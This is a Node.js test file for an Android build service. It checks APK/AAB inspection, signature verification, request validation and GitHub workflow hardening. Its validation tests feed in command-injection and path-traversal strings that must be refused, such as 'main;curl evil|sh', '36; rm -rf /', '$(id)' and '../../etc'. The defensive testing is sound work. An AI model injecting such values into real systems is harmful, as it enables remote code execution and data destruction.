const { test } = require('node:test');
const assert = require('node:assert/strict');
const { execFileSync, spawnSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { parseBadging, parseApksigner, jarsignerVerified, parseAabManifest } = require('../dist/inspect/artifact-inspector');
const { toBuildType, artifactChecks } = require('../dist/cli/finalize');

// ── Artifact inspection ──────────────────────────────────────────────────────

test('aapt2 badging: package, versions, SDKs, permissions, debuggable', () => {
  const out = [
    "package: name='pro.afusma.app' versionCode='7' versionName='1.2.0' platformBuildVersionName='16' compileSdkVersion='36' compileSdkVersionCodename='16'",
    "minSdkVersion:'24'",
    "targetSdkVersion:'36'",
    "uses-permission: name='android.permission.INTERNET'",
    "uses-permission: name='android.permission.CAMERA'",
    "uses-permission: name='android.permission.INTERNET'",
    'application-debuggable',
  ].join('\n');
  const b = parseBadging(out);
  assert.equal(b.packageName, 'pro.afusma.app');
  assert.equal(b.versionCode, '7');
  assert.equal(b.versionName, '1.2.0');
  assert.equal(b.compileSdk, '36');
  assert.equal(b.minSdk, '24');
  assert.equal(b.targetSdk, '36');
  assert.equal(b.debuggable, true);
  assert.deepEqual(b.permissions, ['android.permission.CAMERA', 'android.permission.INTERNET']);
});

test('apksigner: verified only with "Verifies" and a zero exit', () => {
  const out = 'Verifies\nVerified using v1 scheme (JAR signing): false\nVerified using v2 scheme (APK Signature Scheme v2): true\nSigner #1 certificate DN: CN=Android Debug, O=Android, C=US\nSigner #1 certificate SHA-256 digest: 7051ac40\n';
  const s = parseApksigner(out, true);
  assert.equal(s.verified, true);
  assert.deepEqual(s.schemes, ['v2']);
  assert.deepEqual(s.signerSha256, ['7051ac40']);
  assert.equal(parseApksigner('DOES NOT VERIFY\nERROR: missing META-INF', false).verified, false);
});

// Regression (UFUS release AAB, 2026-12-01): `jarsigner -verify -strict` rejects every
// self-signed certificate, i.e. every Android upload key, so a correctly signed AAB
// was reported as unsigned. The verdict now comes from the non-strict exact line.
test('jarsigner: self-signed upload key verifies; signer errors and unsigned do not', () => {
  const selfSigned = 'jar verified.\n\nWarning: \nThis jar contains entries whose signer certificate is self-signed.\n';
  assert.equal(jarsignerVerified(selfSigned, true), true);
  assert.equal(jarsignerVerified('jar verified, with signer errors.\n', true), false);
  assert.equal(jarsignerVerified('jar is unsigned.\n', true), false);
  assert.equal(jarsignerVerified('jar verified.\n', false), false);
});

test('AAB protobuf manifest: package, SDKs, permissions and debuggable', () => {
  const varint = (n) => { const o = []; while (n > 127) { o.push((n & 127) | 128); n = Math.floor(n / 128); } o.push(n); return Buffer.from(o); };
  const ld = (f, b) => Buffer.concat([varint(f * 8 + 2), varint(b.length), b]);
  const s = (f, v) => ld(f, Buffer.from(v));
  const attr = (n, v) => ld(4, Buffer.concat([s(2, n), s(3, v)]));
  const el = (name, attrs, children = []) => ld(1, Buffer.concat([s(3, name), ...attrs, ...children.map((c) => ld(5, c))]));
  const manifest = el('manifest', [attr('package', 'pro.afusma.app'), attr('versionName', '1.0.0'), attr('versionCode', '1')], [
    el('uses-sdk', [attr('minSdkVersion', '24'), attr('targetSdkVersion', '36')]),
    el('uses-permission', [attr('name', 'android.permission.INTERNET')]),
    el('uses-permission', [attr('name', 'android.permission.CAMERA')]),
    el('application', [attr('debuggable', 'true')]),
  ]);
  const m = parseAabManifest(manifest);
  assert.equal(m.packageName, 'pro.afusma.app');
  assert.equal(m.targetSdk, '36');
  assert.equal(m.minSdk, '24');
  assert.equal(m.debuggable, true);
  assert.deepEqual(m.permissions, ['android.permission.CAMERA', 'android.permission.INTERNET']);
});

// ── Request mapping and checks ───────────────────────────────────────────────

test('artifact/mode map to pipeline build types, debug AAB included', () => {
  assert.equal(toBuildType('apk', 'debug'), 'DEBUG');
  assert.equal(toBuildType('APK', 'release'), 'RELEASE');
  assert.equal(toBuildType('aab', 'release'), 'AAB');
  assert.equal(toBuildType('aab', 'debug'), 'AAB_DEBUG');
  assert.throws(() => toBuildType('ipa', 'debug'), /apk or aab/);
});

test('checks fail a debuggable release, an unverified signature and a wrong package', () => {
  const info = { sizeBytes: 10, zipIntegrity: true, packageName: 'a.b', targetSdk: '35', debuggable: true, permissions: [], signature: { verified: false, schemes: [], signerSha256: [], signerSubject: [] } };
  const failed = artifactChecks(info, 'RELEASE', { packageName: 'c.d', targetSdk: 36 }).filter((c) => !c.ok).map((c) => c.name);
  assert.deepEqual(failed.sort(), ['expected-package', 'expected-target-sdk', 'not-debuggable', 'signature']);
  // deferred signing: the unsigned build is not failed for lacking a signature
  assert.ok(!artifactChecks(info, 'RELEASE', {}, false).some((c) => c.name === 'signature'));
});

// ── Request validation (scripts/serverless/validate-request.sh) ──────────────

const script = path.join(__dirname, '..', '..', 'scripts', 'serverless', 'validate-request.sh');
function validate(env) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'req-'));
  const allow = path.join(dir, 'allow.txt');
  fs.writeFileSync(allow, '# comment\nAiWorkPay-SASU/AFUS-MA\ncortexAI-2025/*\n');
  const out = path.join(dir, 'out');
  const r = spawnSync('bash', [script, allow, out], { env: { PATH: process.env.PATH, ...env }, encoding: 'utf8' });
  const outputs = fs.existsSync(out) ? Object.fromEntries(fs.readFileSync(out, 'utf8').trim().split('\n').map((l) => l.split(/=(.*)/s).slice(0, 2))) : {};
  fs.rmSync(dir, { recursive: true, force: true });
  return { code: r.status, stderr: r.stderr, outputs };
}

test('validate-request: UFUS request is accepted, commit wins over ref', () => {
  const sha = 'a'.repeat(40);
  const r = validate({ REQ_REPOSITORY: 'aiworkpay-sasu/afus-ma', REQ_REF: 'main', REQ_COMMIT: sha, REQ_SOURCE_DIR: 'mobile', REQ_FRAMEWORK: 'CAPACITOR', REQ_ARTIFACT: 'aab', REQ_MODE: 'release', REQ_JAVA: '21', REQ_ANDROID_SDK: '36', REQ_EXPECT_PACKAGE: 'pro.afusma.app' });
  assert.equal(r.code, 0, r.stderr);
  assert.equal(r.outputs.checkout_ref, sha);
  assert.equal(r.outputs.release, 'true');
  assert.equal(r.outputs.source_dir, 'mobile');
});

test('validate-request: owner wildcard matches, unknown repositories are refused', () => {
  assert.equal(validate({ REQ_REPOSITORY: 'cortexAI-2025/anything', REQ_REF: 'main' }).code, 0);
  const r = validate({ REQ_REPOSITORY: 'evil/repo', REQ_REF: 'main' });
  assert.equal(r.code, 1);
  assert.match(r.stderr, /not in allow\.txt/);
});

test('validate-request: injection and traversal attempts are refused', () => {
  const base = { REQ_REPOSITORY: 'cortexAI-2025/x', REQ_REF: 'main' };
  for (const bad of [
    { REQ_REF: 'main;curl evil|sh' },
    { REQ_REF: '../../etc' },
    { REQ_REF: '--upload-pack=x' },
    { REQ_COMMIT: 'abc123' },
    { REQ_SOURCE_DIR: '../other' },
    { REQ_SOURCE_DIR: 'mobile/../../x' },
    { REQ_SOURCE_DIR: '/etc' },
    { REQ_SOURCE_DIR: 'a b' },
    { REQ_BACKEND_URL: 'http://plain.example' },
    { REQ_BACKEND_URL: 'https://x.example/$(id)' },
    { REQ_REQUIRE_PERMISSIONS: 'CAMERA;rm' },
    { REQ_EXPECT_SIGNER_SHA256: 'abc' },
    { REQ_JAVA: '11' },
    { REQ_ANDROID_SDK: '36; rm -rf /' },
    { REQ_FRAMEWORK: 'IONIC' },
    { REQ_EXPECT_PACKAGE: 'not a package' },
    { REQ_REQUEST_ID: 'x`id`' },
    { REQ_REPOSITORY: 'cortexAI-2025/x/../y' },
  ]) {
    const r = validate({ ...base, ...bad });
    assert.equal(r.code, 1, `accepted ${JSON.stringify(bad)}`);
  }
});

test('workflow: no ${{ }} expression inside a run: block, actions pinned to SHAs', () => {
  const yml = fs.readFileSync(path.join(__dirname, '..', '..', '.github', 'workflows', 'universal-build.yml'), 'utf8');
  const lines = yml.split('\n');
  for (let i = 0; i < lines.length; i++) {
    const m = lines[i].match(/^(\s*)(- )?run: ?(\|)?(.*)$/);
    if (!m) continue;
    if (m[3]) {
      const indent = m[1].length + (m[2] ? 2 : 0);
      for (let j = i + 1; j < lines.length && (lines[j].trim() === '' || lines[j].search(/\S/) > indent); j++) {
        assert.ok(!lines[j].includes('${{'), `expression in run block line ${j + 1}`);
      }
    } else {
      assert.ok(!m[4].includes('${{'), `expression in run line ${i + 1}`);
    }
  }
  for (const u of yml.match(/uses: \S+/g)) assert.match(u, /@[0-9a-f]{40}$/, u);
  assert.match(yml, /^permissions:\n  contents: read$/m);
  assert.ok(!/^\s+(push|pull_request):/m.test(yml), 'must not trigger on push/pull_request');
});

test('workflow: the build job never receives a signing secret', () => {
  const yml = fs.readFileSync(path.join(__dirname, '..', '..', '.github', 'workflows', 'universal-build.yml'), 'utf8');
  const build = yml.slice(yml.indexOf('\n  build:'), yml.indexOf('\n  sign:'));
  assert.ok(!/SIGNING_|KEYSTORE/.test(build), 'signing material referenced in the build job');
  const sign = yml.slice(yml.indexOf('\n  sign:'));
  assert.ok(!/path: source/.test(sign), 'sign job must not check out the project');
});

test('validate-request: Android version inputs (UFUS update after rc.5 = 105)', () => {
  const base = { REQ_REPOSITORY: 'cortexAI-2025/AFUS-MA', REQ_REF: 'main' };
  const ok = validate({ ...base, REQ_VERSION_CODE: '106', REQ_VERSION_NAME: '1.0.0-rc.6', REQ_MIN_VERSION_CODE: '105' });
  assert.equal(ok.code, 0, ok.stderr);
  assert.equal(ok.outputs.version_code, '106');
  assert.equal(ok.outputs.version_name, '1.0.0-rc.6');
  assert.equal(ok.outputs.min_version_code, '105');
  const none = validate(base);
  assert.equal(none.code, 0);
  assert.equal(none.outputs.version_code, '');
  for (const bad of [
    { REQ_VERSION_CODE: '0' }, { REQ_VERSION_CODE: '2100000001' }, { REQ_VERSION_CODE: '106;id' }, { REQ_VERSION_CODE: '1.5' },
    { REQ_VERSION_NAME: '1.0 -Pevil=1' }, { REQ_VERSION_NAME: "1.0'" }, { REQ_VERSION_NAME: '$(id)' },
    { REQ_MIN_VERSION_CODE: 'x' },
    { REQ_VERSION_CODE: '105', REQ_MIN_VERSION_CODE: '105' },   // reuse: refused
    { REQ_VERSION_CODE: '1', REQ_MIN_VERSION_CODE: '105' },     // regression: refused
  ]) {
    const r = validate({ ...base, ...bad });
    assert.equal(r.code, 1, JSON.stringify(bad));
  }
});
